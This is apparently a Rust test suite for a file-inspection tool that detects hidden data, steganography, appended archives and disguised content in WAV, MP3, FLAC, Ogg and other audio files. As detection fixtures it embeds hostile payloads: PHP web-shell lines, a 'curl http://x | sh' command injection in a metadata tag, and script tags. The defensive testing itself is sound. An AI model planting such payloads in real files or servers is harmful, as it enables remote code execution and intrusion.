//! The static audio checks (FM-140…154 and the existing rules on audio):
//! generated clean files raise nothing, every hidden-data variant is found,
//! and damaged or hostile files never panic or hang.

use filia_inspect::source::SliceBytes;
use filia_inspect::{Ruleset, analyze};
use filia_testkit::Rng;
use filia_testkit::audio::*;
use std::collections::BTreeSet;
use std::time::{Duration, Instant};

fn rules_for(name: &str, bytes: &[u8]) -> BTreeSet<String> {
    let rules = Ruleset::bundled();
    let (a, members) = analyze(&mut SliceBytes(bytes), name).unwrap();
    let mut hits = rules.evaluate(&a);
    for m in &members {
        hits.extend(rules.evaluate(&m.analysis));
    }
    hits.into_iter()
        .map(|h| rules.rules[h.rule].info.id.clone())
        .collect()
}

fn signals(name: &str, bytes: &[u8]) -> Vec<String> {
    let (a, _) = analyze(&mut SliceBytes(bytes), name).unwrap();
    a.signals
        .iter()
        .map(|s| format!("{}: {}", s.id, s.detail))
        .collect()
}

fn set(ids: &[&str]) -> BTreeSet<String> {
    ids.iter().map(|s| s.to_string()).collect()
}

fn detected(name: &str, bytes: &[u8]) -> Option<&'static str> {
    analyze(&mut SliceBytes(bytes), name).unwrap().0.detected
}

fn zip_file() -> Vec<u8> {
    let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    w.start_file("payload.txt", zip::write::SimpleFileOptions::default())
        .unwrap();
    std::io::Write::write_all(&mut w, &Rng::new(3).bytes(3000)).unwrap();
    w.finish().unwrap().into_inner()
}

#[test]
fn types_are_recognised() {
    assert_eq!(detected("a.wav", &wav_clean(0.1)), Some("wav"));
    assert_eq!(detected("a.mp3", &mp3_clean(5)), Some("mp3"));
    let mut bare = Vec::new();
    for _ in 0..5 {
        bare.extend(mp3_frame(false, 0));
    }
    assert_eq!(detected("a.mp3", &bare), Some("mp3"));
    assert_eq!(detected("a.flac", &flac_clean(2)), Some("flac"));
    // FLAC behind an ID3 tag
    let tagged = [id3v23(&[(b"TIT2", id3_text("x"))], &[0; 16]), flac_clean(2)].concat();
    assert_eq!(detected("a.flac", &tagged), Some("flac"));
    assert_eq!(detected("a.ogg", &ogg_clean()), Some("ogg"));
    assert_eq!(detected("a.m4a", &m4a(b"Song")), Some("m4a"));
    let adts: Vec<u8> = (0..5).flat_map(|_| adts_frame(200)).collect();
    assert_eq!(detected("a.aac", &adts), Some("adts"));
    assert_eq!(detected("a.aif", &aiff(1, 8000, &[0; 400])), Some("aiff"));
    // AMR starts with "#!", it is not a script
    assert_eq!(detected("a.amr", b"#!AMR\n\x3c\x48\xf5\x1f"), Some("amr"));
}

#[test]
fn clean_audio_raises_nothing() {
    let empty = set(&[]);
    assert_eq!(rules_for("tone.wav", &wav_clean(7.0)), empty);
    assert_eq!(rules_for("song.mp3", &mp3_clean(40)), empty);
    assert_eq!(rules_for("song.flac", &flac_clean(4)), empty);
    let tagged = [id3v23(&[(b"TIT2", id3_text("x"))], &[0; 16]), flac_clean(2)].concat();
    assert_eq!(rules_for("song.flac", &tagged), empty);
    assert_eq!(rules_for("voice.ogg", &ogg_clean()), empty);
    assert_eq!(rules_for("voice.opus", &ogg_clean()), empty);
    assert_eq!(rules_for("song.m4a", &m4a(b"Song")), empty);
    let adts: Vec<u8> = (0..20).flat_map(|_| adts_frame(200)).collect();
    assert_eq!(rules_for("song.aac", &adts), empty);
    let pcm = le16(&tone16(8000, 1, 8000, 1));
    let be: Vec<u8> = pcm.chunks(2).flat_map(|c| [c[1], c[0]]).collect();
    assert_eq!(rules_for("tone.aiff", &aiff(1, 8000, &be)), empty);
    // 24-bit padded from 16 bits, without hidden bits: the low byte is zero
    let s = tone16(70_000, 1, 44_100, 2);
    let d24: Vec<u8> = s
        .iter()
        .flat_map(|&v| {
            let b = v.to_le_bytes();
            [0, b[0], b[1]]
        })
        .collect();
    assert_eq!(
        rules_for("t24.wav", &wav_with_data(1, 44_100, 24, &d24)),
        empty
    );
    // a RIFF size set too small by its writer, the samples to the end of the file
    let mut w = wav_clean(0.2);
    let n = u32::from_le_bytes([w[4], w[5], w[6], w[7]]) - 12;
    w[4..8].copy_from_slice(&n.to_le_bytes());
    assert_eq!(rules_for("short.wav", &w), empty);
    // a streamed WAV whose sizes were never filled in is only cut off (info)
    let mut w = wav_clean(0.2);
    w[4..8].copy_from_slice(&0xFFFF_FFFFu32.to_le_bytes());
    assert_eq!(rules_for("rec.wav", &w), set(&["FM-023"]));
}

#[test]
fn base64_samples_fm140() {
    let mut payload = Rng::new(9).bytes(12_000);
    for b in payload.iter_mut() {
        *b ^= 0x5A;
    }
    let w = wav_with_data(1, 44_100, 16, &base64(&payload));
    assert_eq!(rules_for("ringtone.wav", &w), set(&["FM-140"]));
    // also in AIFF
    assert!(rules_for("ring.aiff", &aiff(1, 8000, &base64(&payload))).contains("FM-140"));
}

#[test]
fn deepsound_fm141() {
    let mut data = le16(&tone16(20_000, 2, 44_100, 4));
    deepsound_header(&mut data, 1000, 4, true);
    let w = wav_with_data(2, 44_100, 16, &data);
    assert_eq!(rules_for("song.wav", &w), set(&["FM-141"]));
    let s = signals("song.wav", &w);
    assert!(
        s.iter()
            .any(|s| s.contains("normal") && s.contains("encrypted")),
        "{s:?}"
    );
}

#[test]
fn noise_samples_fm142() {
    let data = Rng::new(5).bytes(1_300_000);
    let w = wav_with_data(2, 44_100, 16, &data);
    assert_eq!(rules_for("noise.wav", &w), set(&["FM-142"]));
}

#[test]
fn lsb_only_fm143() {
    // 16-bit audio padded to 24 bits, a message in bit 0
    let mut r = Rng::new(6);
    let s = tone16(70_000, 1, 44_100, 2);
    let d24: Vec<u8> = s
        .iter()
        .flat_map(|&v| {
            let b = v.to_le_bytes();
            [r.range(0, 2) as u8, b[0], b[1]]
        })
        .collect();
    assert_eq!(
        rules_for("stego.wav", &wav_with_data(1, 44_100, 24, &d24)),
        set(&["FM-143"])
    );
    // LSB replacement on digital silence: only 0 and +1
    let mut data = le16(&tone16(4000, 1, 8000, 3));
    for _ in 0..16_000 {
        data.extend_from_slice(&(r.range(0, 2) as i16).to_le_bytes());
    }
    data.extend(le16(&tone16(4000, 1, 8000, 3)));
    assert_eq!(
        rules_for("quiet.wav", &wav_with_data(1, 8000, 16, &data)),
        set(&["FM-143"])
    );
    // real silence (zeros) is fine
    let mut data = le16(&tone16(4000, 1, 8000, 3));
    data.extend(vec![0u8; 32_000]);
    assert_eq!(
        rules_for("quiet.wav", &wav_with_data(1, 8000, 16, &data)),
        set(&[])
    );
}

#[test]
fn filler_fm144_fm153() {
    let data = le16(&tone16(2000, 2, 44_100, 1));
    let junk = |body: &[u8]| {
        wav_of(&[
            chunk(b"fmt ", &fmt(2, 44_100, 16)),
            chunk(b"JUNK", body),
            chunk(b"data", &data),
        ])
    };
    assert_eq!(rules_for("a.wav", &junk(&[0; 200])), set(&[]));
    assert_eq!(
        rules_for("a.wav", &junk(&Rng::new(1).bytes(300))),
        set(&["FM-144"])
    );
    assert_eq!(rules_for("a.wav", &junk(b"hello")), set(&["FM-153"]));
    // a ZIP in FLAC PADDING: hidden, and its archive signature is seen
    let f = flac_with(2, &[], &zip_file());
    let r = rules_for("a.flac", &f);
    assert!(r.contains("FM-144"), "{r:?}");
    // ID3v2 padding
    let mut m = id3v23(&[(b"TIT2", id3_text("x"))], &Rng::new(2).bytes(500));
    for _ in 0..10 {
        m.extend(mp3_frame(false, 0x55));
    }
    assert_eq!(rules_for("a.mp3", &m), set(&["FM-144"]));
    // OpusTags padding whose first byte is even must be empty
    let mut pad = Rng::new(4).bytes(400);
    pad[0] = 0x42;
    let o = opus_stream(1, 3, &opus_tags("TITLE=x", &pad)).concat();
    assert_eq!(rules_for("a.opus", &o), set(&["FM-144"]));
    // odd first byte: private data of the encoder, kept
    pad[0] = 0x43;
    let o = opus_stream(1, 3, &opus_tags("TITLE=x", &pad)).concat();
    assert_eq!(rules_for("a.opus", &o), set(&[]));
}

#[test]
fn unknown_blocks_fm145() {
    let data = le16(&tone16(2000, 2, 44_100, 1));
    let w = wav_of(&[
        chunk(b"fmt ", &fmt(2, 44_100, 16)),
        chunk(b"evil", b"abcd"),
        chunk(b"data", &data),
    ]);
    assert_eq!(rules_for("a.wav", &w), set(&["FM-145"]));
    let app = flac_block(2, false, b"xyzwsome data");
    assert_eq!(
        rules_for("a.flac", &flac_with(2, &[app], &[0; 8])),
        set(&["FM-145"])
    );
    // registered APPLICATION ids are fine
    let app = flac_block(2, false, b"riffsome data");
    assert_eq!(
        rules_for("a.flac", &flac_with(2, &[app], &[0; 8])),
        set(&[])
    );
}

#[test]
fn extra_streams_fm146_fm154() {
    let data = le16(&tone16(2000, 2, 44_100, 1));
    let w = wav_of(&[
        chunk(b"fmt ", &fmt(2, 44_100, 16)),
        chunk(b"data", &data),
        chunk(b"data", &data),
    ]);
    assert_eq!(rules_for("a.wav", &w), set(&["FM-146"]));
    // two Opus streams at once
    let a = opus_stream(1, 3, &opus_tags("TITLE=a", &[]));
    let b = opus_stream(2, 3, &opus_tags("TITLE=b", &[]));
    let mut pages = vec![a[0].clone(), b[0].clone()];
    pages.extend(a[1..].iter().cloned());
    pages.extend(b[1..].iter().cloned());
    assert_eq!(rules_for("a.ogg", &pages.concat()), set(&["FM-146"]));
    // one after the other: chained, information only
    let chained = [a.concat(), b.concat()].concat();
    assert_eq!(rules_for("a.ogg", &chained), set(&["FM-154"]));
}

#[test]
fn gaps_between_frames_fm147() {
    let zip = zip_file();
    let mut m = mp3_clean(0);
    m.truncate(m.len() - 128);
    for i in 0..20 {
        if i == 10 {
            m.extend_from_slice(&zip);
        }
        m.extend(mp3_frame(false, 0x55));
    }
    let r = rules_for("a.mp3", &m);
    assert!(r.contains("FM-147"), "{r:?}");
    // the ZIP is checked as an archive of its own
    assert!(r.contains("FM-060"), "{r:?}");
    // a few damaged bytes are not reported
    let mut m = Vec::new();
    for i in 0..20 {
        if i == 10 {
            m.extend_from_slice(b"\x12\x34\x56");
        }
        m.extend(mp3_frame(false, 0x55));
    }
    assert_eq!(rules_for("a.mp3", &m), set(&[]));
    // FLAC
    let f = flac_clean(3);
    let lens: Vec<usize> = (0..3)
        .map(|i| flac_frame(i, u64::from(i) + 1).len())
        .collect();
    // the start of the second frame
    let cut = f.len() - lens.iter().sum::<usize>() + lens[0];
    let mut g = f[..cut].to_vec();
    g.extend(Rng::new(8).bytes(3000));
    g.extend_from_slice(&f[cut..]);
    let r = rules_for("a.flac", &g);
    assert!(r.contains("FM-147"), "{r:?} {:?}", signals("a.flac", &g));
    // Ogg: junk between pages
    let p = opus_stream(1, 3, &opus_tags("TITLE=a", &[]));
    let mut o = p[..3].concat();
    o.extend(Rng::new(9).bytes(2000));
    o.extend(p[3..].concat());
    assert_eq!(rules_for("a.ogg", &o), set(&["FM-147"]));
}

#[test]
fn header_bits_fm148() {
    let mut m = Vec::new();
    for i in 0..30 {
        m.extend(mp3_frame(i % 2 == 1, 0x55));
    }
    assert_eq!(rules_for("a.mp3", &m), set(&["FM-148"]));
    // changed once (joined files): fine
    let mut m = Vec::new();
    for i in 0..30 {
        m.extend(mp3_frame(i >= 15, 0x55));
    }
    assert_eq!(rules_for("a.mp3", &m), set(&[]));
}

#[test]
fn appended_and_disguised() {
    let zip = zip_file();
    for (name, f) in [
        ("a.wav", wav_clean(0.2)),
        ("a.mp3", mp3_clean(10)),
        ("a.flac", flac_clean(2)),
        ("a.ogg", ogg_clean()),
        ("a.m4a", m4a(b"x")),
    ] {
        let r = rules_for(name, &[f.clone(), zip.clone()].concat());
        assert!(
            r.contains("FM-012"),
            "{name}: {r:?} {:?}",
            signals(name, &[f.clone(), zip.clone()].concat())
        );
        let php = [f.clone(), b"<?php system($_GET['c']); ?>".to_vec()].concat();
        let r = rules_for(name, &php);
        assert!(r.contains("FM-011"), "{name}: {r:?}");
    }
    // a page named .mp3, a ZIP named .wav, random bytes named .flac
    assert!(rules_for("song.mp3", b"<html><script>alert(1)</script></html>").contains("FM-004"));
    assert!(rules_for("song.wav", &zip).contains("FM-005"));
    assert!(rules_for("song.flac", &Rng::new(1).bytes(5000)).contains("FM-007"));
    // MP3 renamed to .wav
    assert!(rules_for("song.wav", &mp3_clean(5)).contains("FM-006"));
}

#[test]
fn tags_are_checked_like_metadata() {
    // PHP in an ID3 comment
    let mut c = vec![0u8];
    c.extend_from_slice(b"eng\0<?php eval($_POST[x]); ?>");
    let mut m = id3v23(&[(b"COMM", c)], &[]);
    for _ in 0..5 {
        m.extend(mp3_frame(false, 0x55));
    }
    assert!(rules_for("a.mp3", &m).contains("FM-042"));
    // a ZIP as cover art: checked as a file
    let mut apic = b"\0image/jpeg\0\x03\0".to_vec();
    apic.extend(zip_file());
    let mut m = id3v23(&[(b"APIC", apic)], &[]);
    for _ in 0..5 {
        m.extend(mp3_frame(false, 0x55));
    }
    let r = rules_for("a.mp3", &m);
    assert!(r.contains("FM-060"), "{r:?}");
    // shell command in a Vorbis comment
    let o = opus_stream(1, 2, &opus_tags("TITLE=$(curl http://x | sh)", &[])).concat();
    assert!(rules_for("a.opus", &o).contains("FM-040"));
    // script in a WAV INFO chunk
    let w = wav_of(&[
        chunk(b"fmt ", &fmt(1, 8000, 16)),
        chunk(
            b"LIST",
            &[
                b"INFO".to_vec(),
                chunk(b"ICMT", b"<script>alert(1)</script>"),
            ]
            .concat(),
        ),
        chunk(b"data", &[0; 100]),
    ]);
    assert!(rules_for("a.wav", &w).contains("FM-043"));
}

#[test]
fn bad_configuration_fm090() {
    let mut f = fmt(2, 44_100, 16);
    f[12] = 3; // block size 3 for 2 × 16 bits
    let w = wav_of(&[chunk(b"fmt ", &f), chunk(b"data", &[0; 100])]);
    assert_eq!(rules_for("a.wav", &w), set(&["FM-090"]));
}

/// Damaged files never panic, hang or allocate without bound.
#[test]
fn mutated_audio_never_breaks_the_checks() {
    let samples = [
        ("a.wav", wav_clean(0.05)),
        ("b.mp3", mp3_clean(6)),
        ("c.flac", flac_clean(2)),
        ("d.ogg", ogg_clean()),
        ("e.aif", aiff(1, 8000, &[1; 300])),
        ("f.aac", (0..6).flat_map(|_| adts_frame(100)).collect()),
    ];
    let rules = Ruleset::bundled();
    let mut r = Rng::new(0x9E37_79B9);
    let started = Instant::now();
    for (name, s) in &samples {
        for round in 0..1500 {
            let mut b = s.clone();
            for _ in 0..1 + r.range(0, 6) {
                let i = r.range(0, b.len());
                match r.range(0, 5) {
                    0 => b[i] = r.next_u64() as u8,
                    1 => b[i] = 0xFF,
                    2 => b.truncate(i.max(1)),
                    3 => {
                        // a huge length field
                        let end = (i + 4).min(b.len());
                        for x in &mut b[i..end] {
                            *x = 0xFF;
                        }
                    }
                    _ => b.insert(i, r.next_u64() as u8),
                }
            }
            let (a, members) = analyze(&mut SliceBytes(&b), name)
                .unwrap_or_else(|e| panic!("{name} round {round}: {e}"));
            let _ = rules.evaluate(&a);
            for m in &members {
                let _ = rules.evaluate(&m.analysis);
            }
        }
    }
    assert!(
        started.elapsed() < Duration::from_secs(120),
        "{:?}",
        started.elapsed()
    );
}

/// Length fields that claim gigabytes on a tiny file: bounded time and memory.
#[test]
fn huge_length_fields_are_bounded() {
    let mut w = wav_clean(0.01);
    let at = w.windows(4).position(|x| x == b"data").unwrap();
    w[at + 4..at + 8].copy_from_slice(&0xFFFF_FFF0u32.to_le_bytes());
    let r = rules_for("a.wav", &w);
    assert!(r.contains("FM-023"), "{r:?}");
    let mut m = b"ID3\x03\0\0\x7F\x7F\x7F\x7F".to_vec();
    m.extend(mp3_frame(false, 0));
    assert!(rules_for("a.mp3", &m).contains("FM-020"));
    let mut f = b"fLaC".to_vec();
    f.extend(flac_block(1, true, &[]));
    f[5..8].copy_from_slice(&[0xFF, 0xFF, 0xFF]);
    assert!(rules_for("a.flac", &f).contains("FM-020"));
    let mut o = ogg_clean();
    o[26] = 255;
    let _ = rules_for("a.ogg", &o);
}
